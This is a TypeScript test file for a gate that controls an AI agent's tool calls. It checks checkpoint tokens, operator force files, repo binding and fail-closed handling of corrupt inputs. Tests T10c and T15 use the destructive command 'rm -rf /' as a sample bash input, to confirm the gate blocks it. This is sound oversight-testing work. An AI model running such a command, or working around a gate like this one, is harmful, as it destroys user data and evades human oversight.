await test("T9: State-1 guidance at binding-fail — start phase emits env CHECKOUT_GUARD_ENFORCE=1 + resolved abs path; plan phase has no prefix", async () => {
  _setRepoForTest(OTHER_REPO);
  try {
    writeToken(new Date().toISOString(), { phase: "start", repo: TEST_REPO, mode: "no-board-skip" }); // repo mismatch → binding-fail
    await withEnv({ AGENT_INFRA_PATH: REPO_ROOT }, () => {
      const g = gateGuidance(makeStep({ name: "check", gate: "checkpoint", token_phase: "start" }));
      ok(g.includes("env CHECKOUT_GUARD_ENFORCE=1"), "State-1 start → ENFORCE prefix emitted");
      ok(g.includes(`${REPO_ROOT}/scripts/parallel_work_check.sh start`), "resolved absolute path form");
      ok(isCheckpointEscape("bash", g.split("run `")[1]!.split("` until")[0]!), "emitted form passes the escape regex");
      const g2 = gateGuidance(checkpointStep()); // plan phase — the start token above is also phase-mismatched → State-1
      ok(!g2.includes("CHECKOUT_GUARD_ENFORCE"), "no ENFORCE prefix for plan phase");
      ok(g2.includes("parallel_work_check.sh plan"), "plan form printed");
    });
  } finally { _setTokenFileForTest(null); _setRepoForTest(null); }
});

// T10 — frozen old-contract proxy + partial-write fixtures (T10a–T10e)
await test("T10a: frozen old-contract proxy — minimal reader (phase/verdict/ts only) advances on a mode+repo+unknown-fields token", () => {
  const d = tmpDir("t10a");
  const p = join(d, "token.json");
  writeFileSync(p, JSON.stringify({ verdict: "CLEAR", phase: "implement", ts: new Date().toISOString(), mode: "no-board-skip", repo: TEST_REPO, card_id: "c1", symbol: "S", future_field: 42 }));
  ok(minimalOldContractReader(p, "implement").ok, "old-contract reader survives additive fields (mode/repo/unknown)");
});

await test("T10b: truncate/partial-write token → named corrupt-token reason + no advance", () => {
  const d = tmpDir("t10b");
  const p = join(d, "token.json");
  writeFileSync(p, '{"verdict":"CLEAR","phase":"plan","ts":'); // truncated mid-write
  _setTokenFileForTest(p);
  _setRepoForTest(TEST_REPO);
  try {
    const r = checkpointTokenOk(checkpointStep(), { enforceBinding: true });
    ok(!r.ok, "truncated token blocks");
    ok(r.reason.includes("corrupt"), "named corrupt reason");
  } finally { _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("T10c: garbage/truncated FORCE file → named handling + no throw + no checkpoint_force_pass + gate does NOT ALLOW", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    _setRepoForTest(TEST_REPO);
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/t10c/SKILL.md", checkpointSkillSteps(), 0);
      writeForceFile("{not json");
      const res = await handlers.tool_call!({ toolName: "bash", toolCallId: "t10c", input: { command: "rm -rf /" } });
      ok(res && res.block, "gate does NOT ALLOW with a garbage force file (a parse-throw would land in the fail-open catch)");
      ok((res.reason as string).includes("malformed"), "reason names the malformed force file");
      equal(_stackForTest()[0]!.stepIndex, 0, "no advance");
      ok(!auditEntries.some((x) => x.event === "checkpoint_force_pass"), "no force_pass (it never passed anything)");
    });
  } finally { auditRelease(); _setForceFileForTest(null); _setRepoForTest(null); }
});

await test("T10d: chmod-000 (unreadable) token file → named corrupt/unreadable reason, NOT a throw reaching the fail-open catch", () => {
  const d = tmpDir("t10d");
  const p = join(d, "token.json");
  writeFileSync(p, JSON.stringify({ verdict: "CLEAR", phase: "plan", ts: new Date().toISOString() }));
  chmodSync(p, 0o000);
  _setTokenFileForTest(p);
  _setRepoForTest(TEST_REPO);
  try {
    const r = checkpointTokenOk(checkpointStep(), { enforceBinding: true });
    ok(!r.ok, "unreadable token blocks");
    ok(r.reason.includes("unreadable") || r.reason.includes("corrupt"), "named corrupt/unreadable reason");
  } finally {
    try { chmodSync(p, 0o600); } catch { /* already gone */ }
    _setTokenFileForTest(null); _setRepoForTest(null);
  }
});

await test("T10d-ext: chmod-000 (unreadable) FORCE file → named malformed handling (NOT silent 'none'), no throw, gate does NOT ALLOW", () => {
  const d = tmpDir("t10d-force");
  const p = join(d, "force.json");
  writeFileSync(p, JSON.stringify({ verdict: "CLEAR", phase: "plan", operator: "daniel", origin: "shell", repo: TEST_REPO, ts: new Date().toISOString() }));
  chmodSync(p, 0o000);
  _setForceFileForTest(p);
  _setRepoForTest(TEST_REPO);
  try {
    // no real token + an UNREADABLE force file: the gate must stay fail-closed
    // and NAME the file (P3-3) — the old read-catch silently returned "none",
    // hiding the operator's bypass from the block reason.
    const r = checkpointTokenOk(checkpointStep(), { enforceBinding: true });
    ok(!r.ok, "unreadable force file does not silently ALLOW");
    ok(r.reason.includes("malformed"), "reason names the malformed force file");
    ok(r.reason.includes(p), "reason names the force file path");
  } finally {
    try { chmodSync(p, 0o600); } catch { /* already gone */ }
    _setForceFileForTest(null); _setRepoForTest(null);
  }
});

await test("T10e: valid-JSON-wrong-SHAPE tokens (null/[]/scalar/{}) → NAMED corrupt reason, no throw, no advance", async () => {
  const shapes: Array<{ label: string; value: unknown }> = [
    { label: "null", value: null },
    { label: "array", value: [] },
    { label: "scalar", value: 42 },
    { label: "empty object", value: {} },
  ];
  for (const s of shapes) {
    const d = tmpDir("t10e");
    const p = join(d, "token.json");
    writeFileSync(p, JSON.stringify(s.value));
    _setTokenFileForTest(p);
    _setRepoForTest(TEST_REPO);
    try {
      const r = checkpointTokenOk(checkpointStep(), { enforceBinding: true });
      ok(!r.ok, `${s.label} → blocks`);
      ok(r.reason.includes("corrupt"), `${s.label} → NAMED corrupt reason (was an empty-reason BLOCK for null)`);
    } finally { _setTokenFileForTest(null); _setRepoForTest(null); }
  }
});

// ── THE INTERPRETER T11 NEEDS, RESOLVED INSTEAD OF ASSUMED (#4258) ───────────
// T11 execs the REAL vendored checker through `scripts/parallel_work_check.sh`,
// whose `PYTHON_BIN` seam (parallel_work_check.sh:49) selects the interpreter —
// so this suite needs a real python that can run a real stdlib-only script. What
// it must NOT do is assume a VERSIONED BINARY NAME is on PATH: not EVERY job that
// runs this suite guarantees one — `extension-tests / unit-test` does not (the
// `verify` job in ci.yml does; see below). `extension-tests / unit-test` is `node-ci.yml`'s Node
// job — its whole input surface is node-version / working-directory / test-glob /
// test-command / script-validate / skill-lint (node-ci.yml:66-88) and it installs
// NO python — so on the runner `python3.12` is not a command there and the
// wrapper's `setsid "$PYTHON_BIN"` exits 127 (`C1: UNKNOWN
// check-timeout-or-error rc=127`, measured on run 46041617479 — `extension-tests /
// unit-test`, which reported `Image: ubuntu-26.04`, Image Release
// ubuntu26/20261122.9). That is NOT the 24.04 image this suite was written against,
// and NOT reproducible on a 24.04 dev box, where /usr/bin/python3.12 IS present;
// it is reproducible anywhere by pointing PYTHON_BIN at a nonexistent name. The
// PR lane hid it: ci.yml's `verify` job installs 3.12 itself (ci.yml:567-570)
// before running this same suite (ci.yml:911).
//
// This is the SHIPPED shape, not a new invention: `scripts/lib/cmux-dispatch-path.sh`
// (`cmux_dispatch_python_resolve`, :159-174, one file over, same defect already
// diagnosed there at :132-138 — "the shipped fallback was
// /Users/…/.local/bin/python3.12 — a Mac-only literal that missed even the Linux
// box this was fixed on") resolves an ORDERED LADDER and refuses with the list it
// tried. Two departures, both STRICTER:
//   * EVERY candidate is version-MEASURED. The shipped helper takes a versioned
//     name at its word to save a subprocess; a test can afford the probe, and a
//     name is not a licence for a 3.9 (cmux-dispatch-path.sh:136-139,
//     test_cmux_dispatch_path.py:361-364).
//   * No candidate → this suite FAILS and names what it tried. The sibling
//     ladders SKIP (test-verdict.mjs:162-166, gate-policy.test.sh:1054-1077); a
//     skip is the one outcome that would turn a missing interpreter into a green.
// The floor is 3.12: the repo's ONE canonical interpreter (ci.yml:513-515), and
// the interpreter the T11 comment originally pinned by name.
const CHECKER_PY_FLOOR: readonly [number, number] = [3, 12];
function resolveCheckerPython(): { bin: string; version: string } {
  const tried: string[] = [];
  const versionOf = (bin: string): string => {
    try {
      return execFileSync(bin, ["-c", "import sys;print('%d.%d.%d'%sys.version_info[:3])"], {
        encoding: "utf-8", stdio: ["ignore", "pipe", "ignore"], timeout: 15_000,
      }).trim();
    } catch { return ""; }   // absent, not executable, or not a python — all the same next-candidate
  };
  for (const cand of ["python3.12", "python3.13", "python3"]) {
    const v = versionOf(cand);
    if (!v) { tried.push(`${cand}(absent-or-unusable)`); continue; }
    tried.push(`${cand}(${v})`);
    const [maj, min] = v.split(".").map(Number);
    if (maj > CHECKER_PY_FLOOR[0] || (maj === CHECKER_PY_FLOOR[0] && min >= CHECKER_PY_FLOOR[1])) {
      return { bin: cand, version: v };
    }
  }
  throw new Error(
    `no python >= ${CHECKER_PY_FLOOR.join(".")} on PATH to run the vendored checker — this suite does NOT ` +
    `skip that check, because a skipped interpreter reads as a pass. Tried: ${tried.join(", ")}. ` +
    `Install one (the repo's canonical interpreter is 3.12) and re-run; an interpreter older than the ` +
    `floor is NOT used, because the wrapper would then fail inside the exec instead of here.`);
}

// T11 — JOINT cross-language test: exec the REAL vendored checker (no-board env
// + temp token file) → feed its ACTUAL token to the REAL checkpointTokenOk →
// ok + the no-board-skip audit path; repo-mismatch variant → named BLOCK; and
// through the T10 minimal old-contract reader → advance (the deploy-window
// WRITE-side contract — token-shape drift goes CI-red independent of manifest).
await test("T11: JOINT checker→enforcer — real vendored checker token advances the real gate + skip audit; mismatch BLOCKs; old-contract reader advances", async () => {
  const d = tmpDir("t11");
  const { seed, originUrl } = makeNoBoardRepo(d);
  const tokenPath = join(d, "token.json");
  const sh = join(REPO_ROOT, "scripts", "parallel_work_check.sh");
  // no-board exec env: clear ALL 14 signal names + symbol/search overrides.
  // PYTHON_BIN is the wrapper's own documented seam and it is the ONLY thing that
  // decides the interpreter: set it to what this box actually HAS (see
  // resolveCheckerPython above — resolved, never assumed, and a hard failure when
  // nothing usable exists). A `python3` that predates the checker is refused by
  // the version measurement rather than left to fail deep inside the exec.
  const checkerPy = resolveCheckerPython();
  console.log(`  · T11 interpreter: ${checkerPy.bin} (${checkerPy.version}) — resolved via PYTHON_BIN`);
  const execEnv: Record<string, string> = { ...(process.env as Record<string, string>) };
  for (const name of NOBOARD_SIGNAL_NAMES) delete execEnv[name];
  for (const name of ["PARALLEL_CHECK_SYMBOL", "GH_TOKEN", "GH_API_BASE", "GH_REPOSITORY", "PARALLEL_CHECK_REPO_SLUG"]) delete execEnv[name];
  execEnv.PYTHON_BIN = checkerPy.bin;
  execEnv.PARALLEL_CHECK_TOKEN_FILE = tokenPath;
  execEnv.PARALLEL_CHECK_REPO = seed; // ops-target chain: --repo → PARALLEL_CHECK_REPO → cwd
  execEnv.CHECKOUT_GUARD_SWARM_ROOT = REPO_ROOT; // a real-ish repo for the guard's foreign-checkout policy
  execEnv.CHECKOUT_GUARD_LOG = join(d, "guard.log");
  execEnv.PARALLEL_CHECK_TIMEOUT_SECS = "20";
  const out = execFileSync("bash", [sh, "start"], { env: execEnv, encoding: "utf-8", timeout: 90_000 }).trim();
  ok(out.includes("C1: CLEAR"), `checker verdict CLEAR (got: ${out})`);
  ok(out.includes("no-board-skip"), "distinguishable skip advisory on the verdict line");
  const token = JSON.parse(readFileSync(tokenPath, "utf-8"));
  equal(token.verdict, "CLEAR");
  equal(token.phase, "start");
  equal(token.mode, "no-board-skip", "token carries the no-board mode field");
  ok(typeof token.repo === "string" && token.repo.length > 0, "token carries the URL-form repo");
  // feed the real token to the real gate (binding via the seed's origin URL)
  _setTokenFileForTest(tokenPath);
  _setRepoForTest(originUrl);
  try {
    const r = checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "start" }), { enforceBinding: true });
    ok(r.ok, r.reason);
    equal(r.mode, "no-board-skip", "mode surfaced");
    // skip-audit path through the real handler (token-driven advance)
    _resetStateForTest();
    _setTokenFileForTest(tokenPath); // _resetStateForTest clears the overrides — restore them
    _setRepoForTest(originUrl);
    const { pi, handlers } = fakePi();
    auditCapture();
    try {
      await withEnv(GATE_ENV, async () => {
        sequenceEnforcer(pi as any);
        _pushSkillForTest("/repo/skills/t11/SKILL.md", [
          makeStep({ name: "check", gate: "checkpoint", token_phase: "start" }),
          makeStep({ name: "impl", gate: "auto" }),
        ], 0);
        await handlers.tool_call!({ toolName: "read", toolCallId: "j1", input: { path: "x" } });
        equal(_stackForTest()[0]!.stepIndex, 1, "advanced via the real checker's token");
        const skip = auditEntries.filter((x) => x.event === "checkpoint_no_board_skip");
        equal(skip.length, 1, "skip audit emitted");
        equal(skip[0]!.token_mode, "no-board-skip");
        equal(skip[0]!.phase, "start");
        equal(skip[0]!.repo, originUrl, "audit repo = the seed's origin URL (sanitized)");
      });
    } finally { auditRelease(); }
    // repo-mismatch variant → named-reason BLOCK
    _setRepoForTest("https://other.example/org/repo.git");
    const m = checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "start" }), { enforceBinding: true });
    ok(!m.ok, "repo-mismatch BLOCK");
    ok(m.reason.includes("repo"), "named repo reason");
    // the T10 minimal old-contract reader advances on the checker's ACTUAL token
    ok(minimalOldContractReader(tokenPath, "start").ok, "old-contract reader advances on the real token");
  } finally { _setTokenFileForTest(null); _setRepoForTest(null); }
});

// T12 — shared-token semantics = contract, not accident: checkpointTokenOk
// NEVER unlinks the token (only the force file is one-shot).
await test("T12: shared-token semantics — token file still EXISTS after an ok-advance; a second same-phase/same-repo checkpoint advances on the same file", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    _setRepoForTest(TEST_REPO);
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      const pair = [
        makeStep({ name: "check1", gate: "checkpoint", token_phase: "plan" }),
        makeStep({ name: "check2", gate: "checkpoint", token_phase: "plan" }),
        makeStep({ name: "impl", gate: "auto" }),
      ];
      const tokenPath = writeTokenPath(new Date().toISOString(), { phase: "plan", repo: TEST_REPO });
      _pushSkillForTest("/repo/skills/t12/SKILL.md", pair, 0);
      await handlers.tool_call!({ toolName: "read", toolCallId: "t12a", input: { path: "x" } });
      equal(_stackForTest()[0]!.stepIndex, 1, "check1 advanced");
      ok(existsSync(tokenPath), "token file still EXISTS after the ok-advance (never unlinked)");
      await handlers.tool_call!({ toolName: "read", toolCallId: "t12b", input: { path: "x" } });
      equal(_stackForTest()[0]!.stepIndex, 2, "check2 advanced on the SAME token (last-writer-wins shared semantics)");
      ok(existsSync(tokenPath), "token survives both advances");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
});

// T13 — interleaved plan→implement: last-writer-wins PHASE semantics.
await test("T13: interleaved plan→implement — the plan gate BLOCKs on the implement token; the implement gate passes", () => {
  try {
    _setRepoForTest(TEST_REPO);
    writeToken(new Date().toISOString(), { phase: "implement", repo: TEST_REPO }); // OTHER session wrote implement
    const plan = checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "plan" }), { enforceBinding: true });
    ok(!plan.ok, "plan gate BLOCKs on the implement token (phase)");
    ok(plan.reason.includes("≠ required"), "named phase reason");
    const impl = checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "implement" }), { enforceBinding: true });
    ok(impl.ok, "implement gate passes on the other session's token");
  } finally { _setTokenFileForTest(null); _setRepoForTest(null); }
});

// T14 — repo env/flag edge + resolveRepo bad-path contract
await test("T14: empty PARALLEL_CHECK_REPO → currentRepo() (never a bound ''); checker --repo X vs enforcer cwd Y → named BLOCK + PARALLEL_CHECK_REPO remediation", async () => {
  _setRepoForTest(TEST_REPO);
  try {
    await withEnv({ PARALLEL_CHECK_REPO: "" }, () => {
      writeToken(new Date().toISOString(), { phase: "plan", repo: TEST_REPO });
      ok(checkpointTokenOk(checkpointStep(), { enforceBinding: true }).ok, "empty env falls through to currentRepo()");
    });
    _setTokenFileForTest(null);
    // --repo X from cwd Y (no env): the enforcer never learns the flag → binds Y
    writeToken(new Date().toISOString(), { phase: "plan", repo: OTHER_REPO }); // token bound to X (the checker ran with --repo X)
    const r = checkpointTokenOk(checkpointStep(), { enforceBinding: true });
    ok(!r.ok, "checker --repo X vs enforcer cwd Y → named BLOCK");
    ok(r.reason.includes("PARALLEL_CHECK_REPO"), "remediation names set PARALLEL_CHECK_REPO to the checkout path");
  } finally { _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("T14: resolveRepo bad paths (nonexistent / plain file / non-git dir) → 'unknown', binding passes via both-'unknown' (a throw would convert BLOCK→ALLOW)", () => {
  const d = tmpDir("t14");
  const nonexistent = join(d, "missing-repo");
  const plainFile = join(d, "file.txt");
  writeFileSync(plainFile, "x");
  const nonGitDir = join(d, "plain-dir");
  mkdirSync(nonGitDir, { recursive: true });
  for (const bad of [nonexistent, plainFile, nonGitDir]) {
    const saved = process.env.PARALLEL_CHECK_REPO;
    process.env.PARALLEL_CHECK_REPO = bad;
    try {
      _setRepoForTest(null); // bindingRepo must fall to resolveRepo(PARALLEL_CHECK_REPO)
      writeToken(new Date().toISOString(), { phase: "plan", repo: "unknown" });
      const r = checkpointTokenOk(checkpointStep(), { enforceBinding: true });
      ok(r.ok, `${bad}: resolveRepo → 'unknown' → both-'unknown' passes (no throw)`);
    } finally {
      _setTokenFileForTest(null);
      _setRepoForTest(null);
      if (saved === undefined) delete process.env.PARALLEL_CHECK_REPO;
      else process.env.PARALLEL_CHECK_REPO = saved;
    }
  }
});

// T14-extension (spec-compliance P1) — the resolveRepo POSITIVE contract:
// PARALLEL_CHECK_REPO is documented as a PATH while token.repo carries the URL
// form; resolveRepo must run `git -C <path> remote get-url origin` and bind
// identically to the checker's GitOps.remote_url. The pre-existing tests only
// pinned the NEGATIVE contract (bad paths → 'unknown'); a regression in
// real-path resolution would go CI-green today without this parity pin.
await test("T14: path-valued PARALLEL_CHECK_REPO → origin-URL parity: matching token passes; divergent-repo token BLOCKs (resolveRepo POSITIVE contract)", async () => {
  const d = tmpDir("t14path");
  const { seed, originUrl } = makeNoBoardRepo(d);
  const saved = process.env.PARALLEL_CHECK_REPO;
  process.env.PARALLEL_CHECK_REPO = seed; // PATH form — the documented contract
  try {
    _setRepoForTest(null); // bindingRepo must fall to resolveRepo(PARALLEL_CHECK_REPO)
    // token.repo = the path's `git remote get-url origin` value (URL form) —
    // the exact value the checker's GitOps.remote_url() would write.
    writeToken(new Date().toISOString(), { phase: "plan", repo: originUrl });
    ok(checkpointTokenOk(checkpointStep(), { enforceBinding: true }).ok,
      "path-valued PARALLEL_CHECK_REPO + matching token.repo → ok (pins resolveRepo path→URL contract)");
    _setTokenFileForTest(null);
    // divergent-repo token (a DIFFERENT origin's URL) → named-reason BLOCK
    writeToken(new Date().toISOString(), { phase: "plan", repo: OTHER_REPO });
    const r = checkpointTokenOk(checkpointStep(), { enforceBinding: true });
    ok(!r.ok, "path-resolved binding vs divergent token → named-reason BLOCK");
    ok(r.reason.includes("repo"), "named repo reason");
  } finally {
    _setTokenFileForTest(null);
    _setRepoForTest(null);
    if (saved === undefined) delete process.env.PARALLEL_CHECK_REPO;
    else process.env.PARALLEL_CHECK_REPO = saved;
  }
});

// T14-variant (#383 Task 3 P3, code-quality) — resolveRepo cache invalidation:
// the cache is keyed on the env VALUE AND the cwd. With a RELATIVE
// PARALLEL_CHECK_REPO (`.`, the natural operator shorthand) the `git -C .`
// binding is cwd-relative, so a mid-session chdir MUST re-resolve — else the
// enforcer stays pinned to the OLD repo while the checker binds the NEW one →
// spurious cross-repo BLOCK. The cache mirrors currentRepo's cwd-keyed
// invalidation: with the old env-only cache, the token for B would BLOCK
// against the cached A binding — this test FAILS on that regression.
await test("T14: RELATIVE PARALLEL_CHECK_REPO=. re-resolves on chdir (cache invalidates with cwd: A's token passes in A; after chdir B's token passes, A's BLOCKs)", async () => {
  const d = tmpDir("t14chdir");
  const repoA = makeNoBoardRepo(join(d, "a"));
  const repoB = makeNoBoardRepo(join(d, "b"));
  const savedCwd = process.cwd();
  const saved = process.env.PARALLEL_CHECK_REPO;
  process.env.PARALLEL_CHECK_REPO = "."; // RELATIVE path — binding is cwd-relative
  try {
    _setRepoForTest(null); // bindingRepo must fall to resolveRepo(PARALLEL_CHECK_REPO)
    // cwd = repo A → resolveRepo(".") binds A
    process.chdir(repoA.seed);
    writeToken(new Date().toISOString(), { phase: "plan", repo: repoA.originUrl });
    ok(checkpointTokenOk(checkpointStep(), { enforceBinding: true }).ok,
      "cwd A: RELATIVE env binds A → matching token passes");
    // chdir to repo B → the cache MUST invalidate (cwd key) and re-resolve to B
    process.chdir(repoB.seed);
    _setTokenFileForTest(null);
    writeToken(new Date().toISOString(), { phase: "plan", repo: repoB.originUrl });
    ok(checkpointTokenOk(checkpointStep(), { enforceBinding: true }).ok,
      "chdir → cache invalidates: RELATIVE env re-binds B → B's token passes (the cached-A binding is gone)");
    // A's token now BLOCKs against the B binding — the old cache would have passed it
    _setTokenFileForTest(null);
    writeToken(new Date().toISOString(), { phase: "plan", repo: repoA.originUrl });
    const r = checkpointTokenOk(checkpointStep(), { enforceBinding: true });
    ok(!r.ok, "chdir → re-resolved to B: A's token BLOCKs (env-only cache regression would have passed it)");
  } finally {
    process.chdir(savedCwd);
    _setTokenFileForTest(null);
    _setRepoForTest(null);
    if (saved === undefined) delete process.env.PARALLEL_CHECK_REPO;
    else process.env.PARALLEL_CHECK_REPO = saved;
  }
});

// T14-extension (spec-compliance P2) — cross-cwd worktree pass: a token bound
// to an origin passes when the enforcer's binding resolves from a DIFFERENT
// cwd of the SAME repo (linked worktrees share the origin remote — the
// mechanism currentRepo() provides). The pre-existing tests covered
// different-repo BLOCK, one-sided overrides, unknown-unknown, unknown-vs-remote,
// and the T8 divergent-URL-format BLOCK — but NOT the same-repo cross-cwd PASS;
// a per-cwd resolution regression would go CI-green today.
await test("T14: cross-cwd worktree pass — token from the seed's origin passes when binding resolves from a linked worktree's cwd (worktrees share the origin URL)", async () => {
  const d = tmpDir("t14wt");
  const bare = join(d, "bare.git");
  execSync(`git init --bare -q -b main "${bare}"`);
  const seed = join(d, "seed");
  execSync(`git clone -q "${bare}" "${seed}"`);
  execSync(`git -C "${seed}" config user.email wt@test.local`);
  execSync(`git -C "${seed}" config user.name wt`);
  writeFileSync(join(seed, "f.txt"), "x\n");
  execSync(`git -C "${seed}" add -A`);
  execSync(`git -C "${seed}" commit -q -m seed`);
  execSync(`git -C "${seed}" push -q origin main`);
  const wt = join(d, "wt");
  execSync(`git -C "${seed}" worktree add -q "${wt}"`); // linked worktree — SAME origin remote as the seed
  const originUrl = execSync(`git -C "${seed}" remote get-url origin`, { encoding: "utf-8" }).trim();
  equal(execSync(`git -C "${wt}" remote get-url origin`, { encoding: "utf-8" }).trim(), originUrl,
    "worktree shares the origin URL (the currentRepo() mechanism)");
  const savedCwd = process.cwd();
  try {
    // no PARALLEL_CHECK_REPO in play — bindingRepo must fall to currentRepo() (cwd)
    await withEnv({ PARALLEL_CHECK_REPO: undefined }, async () => {
      _setRepoForTest(null); // real cwd resolution: currentRepo() from the wt cwd
      writeToken(new Date().toISOString(), { phase: "plan", repo: originUrl }); // token written/bound from the seed's remote
      process.chdir(wt); // enforcer resolves the binding from a DIFFERENT cwd of the SAME repo
      ok(checkpointTokenOk(checkpointStep(), { enforceBinding: true }).ok,
        "same origin URL → PASS across cwds (per-cwd resolution regression would go CI-green today)");
    });
  } finally {
    process.chdir(savedCwd);
    _setTokenFileForTest(null);
    _setRepoForTest(null);
  }
});

// T15 — unset / nonexistent AGENT_INFRA_PATH guidance fail-open guard
await test("T15: AGENT_INFRA_PATH UNSET at a blocked call → guidance does NOT throw + 'set AGENT_INFRA_PATH' (a TypeError would fail-open the gate)", async () => {
  let g: string = "";
  await withEnv({ AGENT_INFRA_PATH: undefined, PARALLEL_CHECK_BIN: undefined }, () => {
    g = gateGuidance(checkpointStep()); // pending checkpoint, gate mode default
  });
  ok(g.includes("set AGENT_INFRA_PATH"), "instruction present, no throw");
  // handler-level: the blocked call STAYS blocked — the fail-open catch never fires
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv({ ...GATE_ENV, AGENT_INFRA_PATH: undefined, PARALLEL_CHECK_BIN: undefined }, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/t15/SKILL.md", checkpointSkillSteps(), 0);
      const res = await handlers.tool_call!({ toolName: "bash", toolCallId: "t15", input: { command: "rm -rf /" } });
      ok(res && res.block, "gate still BLOCKs with AGENT_INFRA_PATH unset (no fail-open conversion)");
      ok(!auditEntries.some((x) => x.event === "handler_error"), "no handler_error — gateGuidance did not throw");
    });
  } finally { auditRelease(); }
});

await test("T15: AGENT_INFRA_PATH SET-but-NONEXISTENT → no throw, runnable form + explicit 'path does not exist' hint", async () => {
  const d = tmpDir("t15b");
  const ghost = join(d, "ghost-agent-infra");
  await withEnv({ AGENT_INFRA_PATH: ghost, PARALLEL_CHECK_BIN: undefined }, () => {
    const g = gateGuidance(checkpointStep());
    ok(g.includes("parallel_work_check.sh plan"), "runnable form still printed");
    ok(g.includes("does not exist"), "explicit path-does-not-exist hint distinguishes it from the unset state");
  });
});

await test("T15-ext (P3-5): PARALLEL_CHECK_BIN SET-but-NONEXISTENT → 'path does not exist' hint fires too, source named generically", async () => {
  const d = tmpDir("t15bin");
  const ghost = join(d, "ghost-checker.sh");
  await withEnv({ AGENT_INFRA_PATH: REPO_ROOT, PARALLEL_CHECK_BIN: ghost }, () => {
    const g = gateGuidance(checkpointStep());
    ok(g.includes(ghost), "runnable form names the PARALLEL_CHECK_BIN path");
    ok(g.includes("does not exist"), "explicit path-does-not-exist hint fires for a ghost PARALLEL_CHECK_BIN too (was: silent unexecutable path)");
    ok(g.includes("PARALLEL_CHECK_BIN"), "hint names the source generically (PARALLEL_CHECK_BIN / AGENT_INFRA_PATH)");
  });
});

await test("print + no override → warn (the #201 default)", () => {
  equal(resolveMode({ PI_MODE: "print" }, "/nonexistent/mode-file"), "warn");
});

await test("print + AGENT_SEQUENCE_MODE=gate → gate (env wins over print default)", () => {
  equal(resolveMode({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "gate" }, "/nonexistent/mode-file"), "gate");
});

await test("print + ELDATO_SEQUENCE_MODE=strict → strict (dual-support)", () => {
  equal(resolveMode({ PI_MODE: "print", ELDATO_SEQUENCE_MODE: "strict" }, "/nonexistent/mode-file"), "strict");
});

await test("print + PI_ENFORCER_MODE=warn → warn", () => {
  equal(resolveMode({ PI_MODE: "print", PI_ENFORCER_MODE: "warn" }, "/nonexistent/mode-file"), "warn");
});

await test("print + MODE_FILE=strict → strict (file beats print default)", () => {
  const d = tmpDir("modefile");
  writeFileSync(join(d, "mode"), "strict\n");
  equal(resolveMode({ PI_MODE: "print" }, join(d, "mode")), "strict");
});

await test("print + env=gate + MODE_FILE=warn → gate (env beats file)", () => {
  const d = tmpDir("modefile2");
  writeFileSync(join(d, "mode"), "warn\n");
  equal(resolveMode({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "gate" }, join(d, "mode")), "gate");
});

await test("print + invalid env value → falls through to file, then warn default", () => {
  const d = tmpDir("modefile3");
  writeFileSync(join(d, "mode"), "gate\n");
  equal(resolveMode({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "bogus" }, join(d, "mode")), "gate");
  equal(resolveMode({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "bogus" }, "/nonexistent/mode-file"), "warn");
});

await test("interactive + no override → gate (unchanged)", () => {
  equal(resolveMode({}, "/nonexistent/mode-file"), "gate");
});

await test("interactive + env=warn → warn", () => {
  equal(resolveMode({ AGENT_SEQUENCE_MODE: "warn" }, "/nonexistent/mode-file"), "warn");
});

await test("interactive + MODE_FILE=strict → strict (file beats interactive default)", () => {
  const d = tmpDir("modefile4");
  writeFileSync(join(d, "mode"), "strict\n");
  equal(resolveMode({}, join(d, "mode")), "strict");
});

// ── #357 Task 4: argv-aware print default (bare-shell `pi -p`) ──
section("resolveMode — argv-aware print default (#357 Task 4)");

await test("bare-shell `pi -p` (argv flag, NO PI_MODE env) → warn (the #201 carve-out reversal)", () => {
  equal(resolveMode({}, "/nonexistent/mode-file", ["pi", "-p", "task"]), "warn");
});

await test("argv --print long flag → warn", () => {
  equal(resolveMode({}, "/nonexistent/mode-file", ["pi", "--print"]), "warn");
});

await test("no print flag in argv + no PI_MODE → gate (interactive unchanged)", () => {
  equal(resolveMode({}, "/nonexistent/mode-file", ["pi"]), "gate");
});

await test("PI_MODE=print env wins even without argv flag → warn", () => {
  equal(resolveMode({ PI_MODE: "print" }, "/nonexistent/mode-file", ["pi"]), "warn");
});

await test("explicit env override beats argv print flag → gate/strict wins", () => {
  equal(resolveMode({ AGENT_SEQUENCE_MODE: "gate" }, "/nonexistent/mode-file", ["pi", "-p"]), "gate");
  equal(resolveMode({ ELDATO_SEQUENCE_MODE: "strict" }, "/nonexistent/mode-file", ["pi", "-p"]), "strict");
});

// ── getExpectedToolsForStep + gateGuidance ───────────
section("getExpectedToolsForStep + gateGuidance");

await test("verifier gate → allow [task, subagent, task_status, task_collect, read, loop_enforcer], block everything else", () => {
  const { allow, block } = getExpectedToolsForStep(makeStep({ gate: "verifier" }));
  deepEqual(allow, ["task", "subagent", "task_status", "task_collect", "read", "loop_enforcer"]);
  ok(block.length === 1 && block[0]!.test("bash"));
});

await test("human_approval gate → read/search/fetch/loop_enforcer only", () => {
  const { allow } = getExpectedToolsForStep(makeStep({ gate: "human_approval" }));
  deepEqual(allow, ["read", "web_search", "web_fetch", "loop_enforcer"]);
});

await test("auto gate → no allow, no block", () => {
  const { allow, block } = getExpectedToolsForStep(makeStep({ gate: "auto" }));
  deepEqual(allow, []);
  deepEqual(block, []);
});

await test("no gate → destructive git/mcp ops blocked", () => {
  const { allow, block } = getExpectedToolsForStep(makeStep({ gate: "" }));
  deepEqual(allow, []);
  ok(block.length === 2);
  ok(block[0]!.test("git push origin main"));
